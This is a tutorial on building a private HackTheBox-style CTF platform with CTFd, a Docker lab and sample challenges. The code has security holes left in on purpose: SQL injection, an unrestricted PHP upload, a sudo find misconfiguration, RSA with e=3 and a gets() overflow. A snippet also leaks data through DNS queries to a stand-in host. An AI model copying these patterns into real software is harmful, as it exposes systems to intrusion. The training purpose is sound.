# 🏗️ BUILD YOUR OWN HTB — Complete Guide

Build your own HackTheBox-style platform from scratch inside this lab.
This covers: CTF platform, creating your own vulnerable machines, challenge design,
flag system, user management, and making it shareable with friends.

---

## Architecture of Your Own HTB

```
cyber-lab/
├── core-network/          ← Already done ✅ (VPN + bridge)
├── ctf-platform/          ← CTFd: the web UI (scoreboard, challenges, flags)
├── challenge-builder/     ← Your own vulnerable machines and challenges
│   ├── web/               ← Custom web app challenges you write
│   ├── pwn/               ← Binary exploitation challenges
│   ├── crypto/            ← Cryptography challenges
│   ├── forensics/         ← PCAP/memory/disk challenges
│   ├── machines/          ← Full Linux/Windows boxes (like HTB machines)
│   └── misc/              ← Steganography, OSINT, scripting
└── flag-server/           ← Central flag validator (optional, for machine-style)
```

---

## Phase 1 — The Platform (CTFd)

CTFd is the exact same platform used by real CTF competitions.
It gives you: challenge listing, flag submission, scoreboard, teams, hints.

```bash
mkdir -p cyber-lab/ctf-platform
```

**`cyber-lab/ctf-platform/docker-compose.yml`:**
```yaml
networks:
  lab_bridge:
    external: true

volumes:
  ctfd_data:
  ctfd_logs:
  ctfd_uploads:

services:

  ctfd:
    image: ctfd/ctfd:latest
    container_name: lab_ctfd
    restart: unless-stopped
    networks: [lab_bridge]
    ports:
      - "8000:8000"       # access at http://localhost:8000
    environment:
      SECRET_KEY: "change-this-to-a-random-string-in-prod"
      DATABASE_URL: "mysql+pymysql://ctfd:ctfdpass@ctfd_db/ctfd"
      REDIS_URL: "redis://ctfd_cache:6379"
      WORKERS: "4"
      LOG_FOLDER: "/var/log/CTFd"
      UPLOAD_FOLDER: "/var/uploads"
    volumes:
      - ctfd_logs:/var/log/CTFd
      - ctfd_uploads:/var/uploads
    depends_on:
      - ctfd_db
      - ctfd_cache

  ctfd_db:
    image: mariadb:10.11
    container_name: lab_ctfd_db
    restart: unless-stopped
    networks: [lab_bridge]
    environment:
      MYSQL_ROOT_PASSWORD: "rootpass"
      MYSQL_DATABASE: ctfd
      MYSQL_USER: ctfd
      MYSQL_PASSWORD: ctfdpass
    volumes:
      - ctfd_data:/var/lib/mysql
    command: [mysqld, --character-set-server=utf8mb4, --collation-server=utf8mb4_unicode_ci]

  ctfd_cache:
    image: redis:alpine
    container_name: lab_ctfd_cache
    restart: unless-stopped
    networks: [lab_bridge]
```

```bash
# Bring it up
docker compose -f cyber-lab/ctf-platform/docker-compose.yml up -d

# Visit http://localhost:8000 → run the setup wizard
# Create your admin account, set your CTF name, theme
```

---

## Phase 2 — How CTFd Challenge Types Work

CTFd supports three types of challenges. Choose based on what you build:

| Type | How the flag works | Use for |
|---|---|---|
| **Standard** | Static flag string, you set it in panel | Most challenges |
| **Dynamic** | Flag decreases in points as more teams solve it | Competitive events |
| **Manual** | Admin reviews submissions | Open-ended / OSINT |

**Flag format (you decide):** `FLAG{your_flag_here}` or `htb{...}` or anything.

---

## Phase 3 — Building Your Own Challenges

### 🌐 WEB Challenges (Easiest to Start)

Write a simple Flask/Node app with a real vulnerability, hide a flag in it.

**Example: Write a SQLi challenge in 10 minutes**

```bash
mkdir -p cyber-lab/challenge-builder/web/sqli-auth-bypass
cd cyber-lab/challenge-builder/web/sqli-auth-bypass
```

**`app.py`:**
```python
from flask import Flask, request, render_template_string
import sqlite3, os

app = Flask(__name__)
FLAG = os.environ.get("FLAG", "FLAG{sql1_byp4ss_m4st3r}")

def get_db():
    db = sqlite3.connect(":memory:")
    db.execute("CREATE TABLE users (id INTEGER, username TEXT, password TEXT, role TEXT)")
    db.execute("INSERT INTO users VALUES (1,'admin','s3cr3t','admin')")
    db.execute("INSERT INTO users VALUES (2,'user','password','user')")
    db.commit()
    return db

@app.route("/", methods=["GET", "POST"])
def login():
    msg = ""
    if request.method == "POST":
        u = request.form["username"]
        p = request.form["password"]
        db = get_db()
        # !! VULNERABLE: direct string interpolation
        q = f"SELECT * FROM users WHERE username='{u}' AND password='{p}'"
        row = db.execute(q).fetchone()
        if row and row[3] == "admin":
            msg = f"Welcome admin! Your flag: {FLAG}"
        elif row:
            msg = "Logged in, but you're not admin."
        else:
            msg = "Invalid credentials."
    return render_template_string("""
    <h2>Login</h2>
    <form method=post>
      Username: <input name=username><br>
      Password: <input name=password type=password><br>
      <input type=submit value=Login>
    </form>
    <p>{{ msg }}</p>
    """, msg=msg)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)
```

**`Dockerfile`:**
```dockerfile
FROM python:3.11-slim
WORKDIR /app
RUN pip install flask
COPY app.py .
CMD ["python", "app.py"]
```

**`docker-compose.yml`:**
```yaml
networks:
  lab_bridge:
    external: true

services:
  sqli-auth:
    build: .
    container_name: lab_chal_sqli
    networks: [lab_bridge]
    ports: ["5001:5000"]
    environment:
      FLAG: "FLAG{sqli_byp4ss_1s_fun_r1ght}"
    restart: unless-stopped
```

```bash
# Build + run your challenge
docker compose up -d --build

# Add it to CTFd:
# Category: Web | Name: "Login Panel" | Flag: FLAG{sqli_byp4ss_1s_fun_r1ght}
# Description: "There's a login page at http://lab_chal_sqli:5000. Can you get in as admin?"
```

---

### 💻 FULL MACHINE Challenges (HTB-style)

A full machine is just a Docker container with:
- Multiple services running
- A `user.txt` flag (low priv)
- A `root.txt` flag (root)
- A deliberate vulnerability chain to exploit

**Minimal machine template:**
```bash
mkdir -p cyber-lab/challenge-builder/machines/mybox
```

**`webshell_vuln.php`** (the vulnerable upload page — allows arbitrary file upload):
```php
<?php
// VULNERABLE: No file type validation — allows .php uploads → RCE
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['file'])) {
    $target = '/var/www/html/uploads/' . basename($_FILES['file']['name']);
    if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
        echo "File uploaded to /uploads/" . htmlspecialchars(basename($target));
    } else {
        echo "Upload failed.";
    }
}
?>
<h2>File Upload</h2>
<form method="POST" enctype="multipart/form-data">
  <input type="file" name="file">
  <input type="submit" value="Upload">
</form>
```

**`Dockerfile`:**
```dockerfile
FROM ubuntu:22.04
ENV DEBIAN_FRONTEND=noninteractive

# Install services
RUN apt-get update && apt-get install -y \
    openssh-server \
    apache2 \
    php \
    libapache2-mod-php \
    netcat-openbsd \
    sudo \
    openssl \
    && apt-get clean && rm -rf /var/lib/apt/lists/*

# Create vulnerable user
RUN useradd -m -s /bin/bash lowpriv && echo "lowpriv:password123" | chpasswd
RUN useradd -m -s /bin/bash admin && echo "admin:$(openssl rand -hex 16)" | chpasswd

# Sudo misconfiguration — lowpriv can run /usr/bin/find as root (priv esc path)
RUN echo "lowpriv ALL=(root) NOPASSWD: /usr/bin/find" >> /etc/sudoers

# Plant flags
RUN echo "FLAG{y0u_g0t_us3r_acc3ss}" > /home/lowpriv/user.txt && chmod 444 /home/lowpriv/user.txt
RUN echo "FLAG{r00t3d_th3_b0x_gg}" > /root/root.txt && chmod 400 /root/root.txt

# Vulnerable web app — file upload with no validation
RUN mkdir -p /var/www/html/uploads && chmod 777 /var/www/html/uploads
COPY webshell_vuln.php /var/www/html/upload.php

# SSH config
RUN mkdir -p /var/run/sshd \
    && sed -i 's/#PasswordAuthentication yes/PasswordAuthentication yes/' /etc/ssh/sshd_config

EXPOSE 22 80

CMD service apache2 start && service ssh start && tail -f /dev/null
```

**`docker-compose.yml`:**
```yaml
networks:
  lab_bridge:
    external: true

services:
  mybox:
    build: .
    container_name: lab_machine_mybox
    hostname: mybox
    networks:
      lab_bridge:
        ipv4_address: 172.20.0.50   # fixed IP like a real HTB machine
    cap_add: [NET_ADMIN]
    restart: unless-stopped
    # NO port forwarding to host — players reach it only through the VPN
```

> **The key insight:** No `ports:` mapping. Players connect through WireGuard VPN to `172.20.0.50` directly — exactly like HTB's VPN model.

---

### 🔑 CRYPTO Challenges

```bash
mkdir -p cyber-lab/challenge-builder/crypto/rsa-small-e
```

**`challenge.py`** (give this to players as the challenge file):
```python
from Crypto.PublicKey import RSA
from Crypto.Util.number import getPrime, bytes_to_long

FLAG = b"FLAG{sm4ll_3xp0n3nt_4ttack_ftw}"
e = 3   # deliberately weak exponent

p = getPrime(512)
q = getPrime(512)
n = p * q
m = bytes_to_long(FLAG)
c = pow(m, e, n)

print(f"n = {n}")
print(f"e = {e}")
print(f"c = {c}")
# Hint: When e is small and m^e < n, no modular reduction happens...
```

**`solve.py`** (your solution — keep secret, use to verify):
```python
import gmpy2
from Crypto.Util.number import long_to_bytes

# c = m^3 (no mod reduction since m^3 < n)
# So m = cube_root(c)
c = <paste c value>
m, exact = gmpy2.iroot(c, 3)
print(long_to_bytes(m))  # FLAG{sm4ll_3xp0n3nt_4ttack_ftw}
```

No Docker needed for crypto — just upload the files to CTFd as attachments.

---

### 🧠 FORENSICS Challenges

```bash
mkdir -p cyber-lab/challenge-builder/forensics/hidden-in-pcap
```

**Generate a challenge PCAP:**
```bash
# Start a capture
tcpdump -i lab_bridge -w challenge.pcap &

# Send the flag hidden in DNS queries (classic technique)
python3 -c "
import socket, base64
flag = 'FLAG{h1dd3n_1n_dns_qu3r13s}'
encoded = base64.b32encode(flag.encode()).decode().lower()
# Each DNS lookup leaks part of the flag
for chunk in [encoded[i:i+20] for i in range(0, len(encoded), 20)]:
    socket.getaddrinfo(f'{chunk}.evil.lab', 80)
"

# Stop capture
kill %1
# Upload challenge.pcap to CTFd as attachment
```

---

### 💣 PWN / Binary Exploitation Challenges

```bash
mkdir -p cyber-lab/challenge-builder/pwn/bof-basic
```

**`vuln.c`** (classic stack buffer overflow):
```c
#include <stdio.h>
#include <string.h>

void win() {
    printf("FLAG{y0u_smashed_th3_stack_like_a_pro}\n");
}

void vuln() {
    char buf[64];
    printf("Input: ");
    gets(buf);   // deliberately unsafe
}

int main() {
    vuln();
    return 0;
}
```

**`Dockerfile`:**
```dockerfile
FROM ubuntu:20.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y \
    gcc \
    gcc-multilib \
    libc6-dev-i386 \
    socat \
    && apt-get clean && rm -rf /var/lib/apt/lists/*
COPY vuln.c .
RUN gcc -o vuln vuln.c -fno-stack-protector -z execstack -no-pie -m32
EXPOSE 1337
CMD ["socat", "TCP-LISTEN:1337,reuseaddr,fork", "EXEC:./vuln"]
```

Players connect: `nc lab_chal_bof 1337` and exploit remotely.

---

## Phase 4 — The Flag System (Automated Validation)

For **machine-style** challenges (user.txt / root.txt), add a flag submission API:

```bash
mkdir -p cyber-lab/flag-server
```

**`flag-server/server.py`:**
```python
from flask import Flask, request, jsonify
import hashlib, os

app = Flask(__name__)

# Map of machine IP → expected flags
FLAGS = {
    "172.20.0.50": {
        "user": "FLAG{y0u_g0t_us3r_acc3ss}",
        "root": "FLAG{r00t3d_th3_b0x_gg}",
    },
    "172.20.0.51": {
        "user": "FLAG{user_flag_box2}",
        "root": "FLAG{root_flag_box2}",
    }
}

@app.route("/submit", methods=["POST"])
def submit():
    data = request.json
    machine_ip = data.get("machine")
    flag_type = data.get("type")   # "user" or "root"
    submitted = data.get("flag")
    
    expected = FLAGS.get(machine_ip, {}).get(flag_type)
    if submitted == expected:
        return jsonify({"result": "correct", "points": 20 if flag_type == "user" else 40})
    return jsonify({"result": "wrong"}), 400

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=9000)
```

Or skip this & just use CTFd's built-in flag submission — paste the flag from the machine into CTFd manually. That's exactly how HTB works too.

---

## Phase 5 — Make It Look Like HTB

```bash
# CTFd supports custom themes
git clone https://github.com/CTFd/ctfd-theme-pixo cyber-lab/ctf-platform/themes/pixo

# Mount as volume in CTFd service:
volumes:
  - ./themes/pixo:/opt/CTFd/CTFd/themes/pixo
```

**Popular CTFd themes:**
- [ctfd-theme-pixo](https://github.com/CTFd/ctfd-theme-pixo) — clean dark theme
- [ctfd-theme-bones](https://github.com/CTFd/ctfd-theme-bones) — minimal
- [CTFd-Matrix-theme](https://github.com/ColdHeat/matrix) — hacker aesthetic

---

## Phase 6 — Share With Friends

```bash
# Option 1: Host on a VPS, share WireGuard peer configs
# Your friends get a WireGuard .conf, connect to your VPN,
# and can reach all machines at their 172.20.0.x IPs

# Option 2: Port-forward CTFd only (public scoreboard, challenges as files)
# Players download challenge files, no VPN needed

# Option 3: Tailscale overlay (easiest for sharing)
docker run -d --name=tailscale-lab \
  --cap-add NET_ADMIN --cap-add SYS_MODULE \
  -v /var/lib/tailscale:/var/lib/tailscale \
  tailscale/tailscale:latest tailscaled
# Then: docker exec tailscale-lab tailscale up
# Share your Tailscale IP with friends — they reach your lab over Tailscale
```

---

## Your Build Roadmap

```
Week 1: Platform
  ✓ Deploy CTFd
  ✓ Create 3 web challenges (SQLi, XSS, IDOR)

Week 2-3: First Machine
  ✓ Build a box with: web vuln → RCE → user.txt → sudo misconfiguration → root.txt
  ✓ Test the full exploit chain yourself

Week 3-4: Crypto + Forensics
  ✓ 2 crypto challenges (Caesar, RSA small-e)
  ✓ 1 forensics challenge (steganography or pcap)

Month 2: Binary Exploitation
  ✓ Stack overflow (no protections)
  ✓ Stack overflow (with canary bypass)
  ✓ Format string vulnerability

Month 3+: Active Directory Machine
  ✓ Samba DC with Kerberoastable accounts
  ✓ Players: enumerate → Kerberoast → crack hash → WinRM → DCSync
```

---

## The Real Secret

> Building a challenge **forces you to know the vulnerability perfectly**.
> You have to write valid vulnerable code, understand why it's exploitable,
> write the solution, and verify the flag is only reachable via the intended path.
>
> This alone makes you a better hacker than 90% of people who only solve challenges.
